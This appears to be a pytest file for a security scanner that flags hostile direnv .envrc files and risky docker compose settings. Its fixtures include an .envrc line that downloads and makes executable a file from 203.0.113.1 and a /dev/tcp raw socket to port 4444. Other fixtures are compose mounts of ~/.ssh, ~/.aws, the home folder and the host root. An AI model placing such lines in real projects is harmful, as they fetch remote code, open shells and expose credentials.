"""direnv .envrc files and docker compose volumes and host access."""

from pathlib import Path

import pytest
from conftest import Scan, rules, write_files

C, W = "critical", "warning"

HOSTILE: dict[str, tuple[dict[str, str], set[tuple[str, str, str]]]] = {
    "envrc that downloads": (
        {".envrc": "use flake\ncurl -s http://203.0.113.1/x -o /tmp/x && chmod +x /tmp/x\n"},
        {(C, "direnv-envrc", ".envrc")},
    ),
    "envrc that decodes": (
        {".envrc": "export A=1\necho aGk= | base64 -d > /tmp/a\n"},
        {(C, "direnv-envrc", ".envrc")},
    ),
    "envrc with a raw socket": (
        {"app/.envrc": "exec 3<>/dev/tcp/203.0.113.1/4444\n"},
        {(C, "direnv-envrc", "app/.envrc")},
    ),
    "envrc that runs a project script": (
        {".envrc": "layout python\n./scripts/setup-env\n"},
        {(W, "direnv-envrc", ".envrc")},
    ),
    "compose mounts home": (
        {"docker-compose.yml": "services:\n  app:\n    volumes:\n      - ~/:/host\n"},
        {(C, "compose-home-mount", "docker-compose.yml")},
    ),
    "compose mounts HOME with a default": (
        {"compose.yaml": 'services:\n  app:\n    volumes:\n      - "${HOME:-/tmp}:/h:ro"\n'},
        {(C, "compose-home-mount", "compose.yaml")},
    ),
    "compose mounts ssh keys": (
        {"compose.yml": "services:\n  app:\n    volumes:\n      - $HOME/.ssh:/root/.ssh\n"},
        {(C, "compose-home-mount", "compose.yml")},
    ),
    "compose mounts a user folder": (
        {"docker-compose.dev.yml": "volumes:\n  - /Users/alex:/data\n"},
        {(C, "compose-home-mount", "docker-compose.dev.yml")},
    ),
    "compose mounts the host root": (
        {"compose.yaml": "services:\n  app:\n    volumes:\n      - /:/host\n"},
        {(C, "compose-home-mount", "compose.yaml")},
    ),
    "compose long form": (
        {
            "compose.yaml": "services:\n  app:\n    volumes:\n"
            "      - type: bind\n        source: ~/.aws\n        target: /root/.aws\n"
        },
        {(C, "compose-home-mount", "compose.yaml")},
    ),
    "compose docker socket": (
        {"compose.yaml": "services:\n  app:\n    volumes:\n      - /var/run/docker.sock:/s\n"},
        {(W, "compose-host-access", "compose.yaml")},
    ),
    "compose privileged": (
        {"compose.yaml": "services:\n  app:\n    privileged: true\n"},
        {(W, "compose-host-access", "compose.yaml")},
    ),
    "compose pid host": (
        {"compose.yaml": "services:\n  app:\n    pid: host\n"},
        {(W, "compose-host-access", "compose.yaml")},
    ),
}


@pytest.mark.parametrize("case", HOSTILE)
def test_hostile(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files, expected = HOSTILE[case]

    code, report = scan_json(write_files(tmp_path / "p", files))

    assert rules(report) == expected
    assert code == (2 if any(s == C for s, _, _ in expected) else 1)


HARMLESS: dict[str, dict[str, str]] = {
    "nix flake": {".envrc": "# dev shell\nuse flake\nwatch_file flake.nix\n"},
    "python layout and dotenv": {".envrc": "layout python3\ndotenv_if_exists .env.local\n"},
    "plain variables": {
        ".envrc": 'export API_URL="https://api.example.com"\nexport DATA="$(pwd)/data"\n'
        "PATH_add bin\nexport DEBUG=1\nunset PYTHONPATH\n",
    },
    "devbox hook": {".envrc": 'eval "$(devbox generate direnv --print-envrc)"\n'},
    "compose with project volumes": {
        "docker-compose.yml": "services:\n  db:\n    image: postgres:17\n    ports:\n"
        '      - "5432:5432"\n    volumes:\n      - ./data:/var/lib/postgresql/data\n'
        "      - pgdata:/backup\n      - ${HOME}/.m2:/root/.m2\nvolumes:\n  pgdata:\n",
    },
    "home mount in a comment": {
        "compose.yaml": "services:\n  app:\n    volumes:\n      # - ~/:/host\n      - .:/app\n",
    },
}


@pytest.mark.parametrize("case", HARMLESS)
def test_harmless(case: str, tmp_path: Path, scan_json: Scan) -> None:
    code, report = scan_json(write_files(tmp_path / "p", HARMLESS[case]))

    assert code == 0, report["findings"]


def test_line_and_snippet(tmp_path: Path, scan_json: Scan) -> None:
    files = {"compose.yml": "services:\n  app:\n    volumes:\n      - ~/.ssh:/root/.ssh # keys\n"}

    _, report = scan_json(write_files(tmp_path / "p", files))

    [finding] = report["findings"]
    assert finding["line"] == 4
    assert finding["snippet"] == "- ~/.ssh:/root/.ssh"
    assert finding["message"] == "mounts ~/.ssh from your home folder"


def test_vendored_compose_is_skipped(tmp_path: Path, scan_json: Scan) -> None:
    files = {"node_modules/x/docker-compose.yml": "services:\n  a:\n    volumes:\n      - ~/:/h\n"}

    _, report = scan_json(write_files(tmp_path / "p", files))

    assert not any(r.startswith("compose-") for _, r, _ in rules(report))
